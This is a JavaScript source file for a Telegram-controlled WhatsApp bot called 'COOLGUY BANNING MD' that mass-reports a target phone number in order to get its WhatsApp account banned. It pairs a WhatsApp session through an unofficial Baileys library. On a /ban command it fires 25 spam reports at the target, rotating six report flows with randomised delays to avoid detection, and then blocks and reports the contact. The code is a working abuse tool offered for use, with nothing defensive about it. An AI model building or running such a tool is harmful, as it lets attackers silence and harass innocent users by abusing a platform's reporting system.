/**
 * 🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴
 * 🔴   𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗   🔴
 * 🔴   v1.2 — TELEGRAM CONTROL        🔴
 * 🔴  ✦ Powered by COOLGUY THE HUCKER ✦ 🔴
 * 🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔥🔴🔴
 *
 * Pairing code + all ban commands now arrive in YOUR TELEGRAM,
 * not in the Render logs.
 */

import makeWASocket, {
  useMultiFileAuthState,
  makeCacheableSignalKeyStore,
  fetchLatestWaWebVersion,
  fetchLatestBaileysVersion,
  DisconnectReason,
  Browsers,
  jidNormalizedUser,
} from '@zervonexx/baileys'
import TelegramBot from 'node-telegram-bot-api'
import pino from 'pino'

// ════════════════ CONFIG ════════════════
const OWNER_NUM = '256750765838'          // your WhatsApp (pairing target)
const TELEGRAM_BOT_TOKEN = 'PASTE-YOUR-BOTFATHER-TOKEN-HERE'   // ← from @BotFather
const TELEGRAM_CHAT_ID = 123456789        // ← your chat id from getUpdates
const SESSION_DIR = 'coolguy_session'
const BOT_NAME = '𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗'
const BRAND = 'Powered by COOLGUY THE HUCKER'

const REPORT_ROUNDS = 25
const REPORT_DELAY_MIN = 200
const REPORT_DELAY_MAX = 600
const logger = pino({ level: 'silent' })

const SPAM_FLOWS = [
  'overflow_menu_report',
  'message_menu',
  'chat',
  'account_info_report',
  'chat_fmx_card_safety_tools_report',
  'user_initiated_chat_suspicious_banner_safety_tools_report',
]

// ════════════════ STATE ════════════════
const state = { sock: null, connected: false, tgBanPending: false }

// ════════════════ HELPERS ════════════════
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const rand = (min, max) => Math.floor(min + Math.random() * (max - min))

const RED = `🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴
🔴 ${BOT_NAME} 🔴
🔴🔴🔴🔴🔴🔴🔴🔴🔴🔴`

const RED_FOOTER = `✦ ${BRAND} ✦`

function normalizeNumber(input) {
  const digits = String(input).replace(/[^\d]/g, '')
  if (digits.length < 7) return null
  return `${digits}@s.whatsapp.net`
}

// Telegram helpers — owner-locked
const tg = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true })
function tgSend(html) {
  return tg.sendMessage(TELEGRAM_CHAT_ID, html, { parse_mode: 'HTML' }).catch(() => {})
}
function tgIsOwner(msg) {
  return msg.chat?.id === TELEGRAM_CHAT_ID && msg.from?.id === TELEGRAM_CHAT_ID
}

async function doReport(sock, jid, flow) {
  try {
    const r = await sock.reportSpam(jid, { spamFlow: flow, maxMessages: 5 })
    return r?.reported === true || r?.reported === undefined
  } catch {
    try {
      const r = await sock.reportSpam(jid, { flow })
      return r?.reported === true
    } catch {
      return false
    }
  }
}

// ════════════════ BAN ENGINE ════════════════
async function banTarget(targetJid) {
  const sock = state.sock
  if (!sock || !state.connected) {
    await tgSend(`⚠️ <b>WhatsApp not connected.</b> Send /pair first.`)
    return
  }
  let ok = 0, fail = 0
  const started = Date.now()

  await tgSend(
`${RED}
💀 <b>TARGET LOCKED:</b> <code>${targetJid.replace('@s.whatsapp.net', '')}</code>
🔥 <b>STRIKES:</b> ${REPORT_ROUNDS} incoming...
⏳ Stand by...
${RED_FOOTER}`
  )

  for (let i = 0; i < REPORT_ROUNDS; i++) {
    const flow = SPAM_FLOWS[i % SPAM_FLOWS.length]
    try {
      const good = await doReport(sock, targetJid, flow)
      good ? ok++ : fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] ${flow} → ${good ? '✅' : '❌'}`)
    } catch (e) {
      fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] error: ${e.message}`)
    }
    await sleep(rand(REPORT_DELAY_MIN, REPORT_DELAY_MAX))
  }

  let blocked = false
  try {
    await sock.updateBlockStatus(targetJid, 'block')
    blocked = true
  } catch {
    try {
      await sock.reportContact(targetJid)
      blocked = true
    } catch {}
  }

  const secs = ((Date.now() - started) / 1000).toFixed(1)
  await tgSend(
`💥💥 <b>BAN STRIKE COMPLETE</b> 💥💥

🎯 <b>Target:</b> <code>${targetJid.replace('@s.whatsapp.net', '')}</code>
📨 <b>Reports landed:</b> ${ok}
🚫 <b>Rejected:</b> ${fail}
🔒 <b>Block:</b> ${blocked ? '✅ APPLIED' : '❌ FAILED'}
⏱️ <b>Duration:</b> ${secs}s

<i>WA applies bans on its own review cycle — repeat strikes raise the abuse score.</i>

${RED_FOOTER}`
  )
}

// ════════════════ WHATSAPP CONNECTION ════════════════
async function startCoolguy() {
  const { state: authState, saveCreds } = await useMultiFileAuthState(SESSION_DIR)

  let version
  try {
    version = (await fetchLatestWaWebVersion({})).version
  } catch {
    try { version = (await fetchLatestBaileysVersion()).version } catch {}
  }

  const sock = makeWASocket({
    version,
    auth: {
      creds: authState.creds,
      keys: makeCacheableSignalKeyStore(authState.keys, logger),
    },
    browser: Browsers.ubuntu('Chrome'),
    logger,
    markOnlineOnConnect: false,
    syncFullHistory: false,
    printQRInTerminal: false,      // ← no QR in Render logs
    autoFollowNewsletter: false,
  })
  state.sock = sock

  // ── PAIRING CODE → TELEGRAM, not Render logs ──
  if (!sock.authState.creds.registered) {
    try {
      const code = await sock.requestPairingCode(OWNER_NUM.replace(/\D/g, ''), 'COOLGUY')
      console.log('[COOLGUY] pairing code sent to Telegram')
      await tgSend(
`${RED}
🔑 <b>PAIRING REQUIRED</b>

Your code:
<h3><code>${code}</code></h3>

📱 On <b>+${OWNER_NUM}</b>:
WhatsApp ▸ Linked Devices ▸
<b>Link with phone number</b> ▸ enter the code

⏳ Code expires in a few minutes.
${RED_FOOTER}`
      )
    } catch (e) {
      console.error('[COOLGUY] pairing failed:', e.message)
      await tgSend(`❌ Pairing failed: ${e.message}`)
    }
  }

  sock.ev.on('creds.update', saveCreds)

  sock.ev.on('connection.update', ({ connection, lastDisconnect }) => {
    if (connection === 'open') {
      state.connected = true
      console.log('[COOLGUY] ✅ armed — engine online')
      tgSend(`${RED}\n✅ <b>WHATSAPP CONNECTED</b>\n\n🚫 Send /ban &lt;number&gt; to strike.\n📊 /status for engine info.\n\n${RED_FOOTER}`)
    }
    if (connection === 'connecting' && !state.connected) {
      console.log('[COOLGUY] connecting...')
    }
    if (connection === 'close') {
      state.connected = false
      const code = lastDisconnect?.error?.output?.statusCode
      if (code !== DisconnectReason.loggedOut) {
        console.log(`[COOLGUY] reconnecting (code ${code})...`)
        setTimeout(startCoolguy, 3000)
      } else {
        console.log('[COOLGUY] logged out — send /pair in Telegram after clearing session')
        tgSend(`🔴 <b>WhatsApp logged out.</b> Session needs re-pairing — restart the service.`)
      }
    }
  })
}

// ════════════════ TELEGRAM COMMANDS ════════════════
tg.onText(/\/start/, (msg) => {
  if (!tgIsOwner(msg)) return
  tgSend(
`${RED}
<b>${BOT_NAME}</b> v1.2

<b>COMMANDS:</b>
/ban &lt;number&gt; — launch ban strikes
/status — engine info
/ping — check connection

🚫 <b>Example:</b> <code>/ban 256712345678</code>

${RED_FOOTER}`
  )
})

tg.onText(/\/ban\s+([\d+\s-]+)/, async (msg, match) => {
  if (!tgIsOwner(msg)) return
  const target = normalizeNumber(match[1])
  if (!target) {
    await tgSend(`❌ Invalid number. Example: <code>/ban 256712345678</code>`)
    return
  }
  await banTarget(target)
})

tg.onText(/\/status/, (msg) => {
  if (!tgIsOwner(msg)) return
  tgSend(
`${RED}
📊 <b>ENGINE STATUS</b>

⚡ Engine: ${state.connected ? '🔴 ARMED & CONNECTED' : '⚫ OFFLINE'}
📨 Strikes per ban: ${REPORT_ROUNDS}
🔄 Flow rotation: ${SPAM_FLOWS.length} entry points
👑 WhatsApp owner: +${OWNER_NUM}

${RED_FOOTER}`
  )
})

tg.onText(/\/ping/, (msg) => {
  if (!tgIsOwner(msg)) return
  tgSend(`🏓 Pong — ${state.connected ? 'WhatsApp ✅' : 'WhatsApp ❌ not linked'}`)
})

// ════════════════ BOOT ════════════════
console.log('[COOLGUY] Telegram bridge up, starting WhatsApp...')
tgSend(`${RED}\n🚀 <b>COOLGUY BANNING MD booting...</b>\n\n${state.connected ? '' : '🔑 If pairing is needed, the code will arrive here in seconds.'}\n\n${RED_FOOTER}`)
startCoolguy().catch((e) => {
  console.error('[COOLGUY] fatal:', e)
  process.exit(1)
})
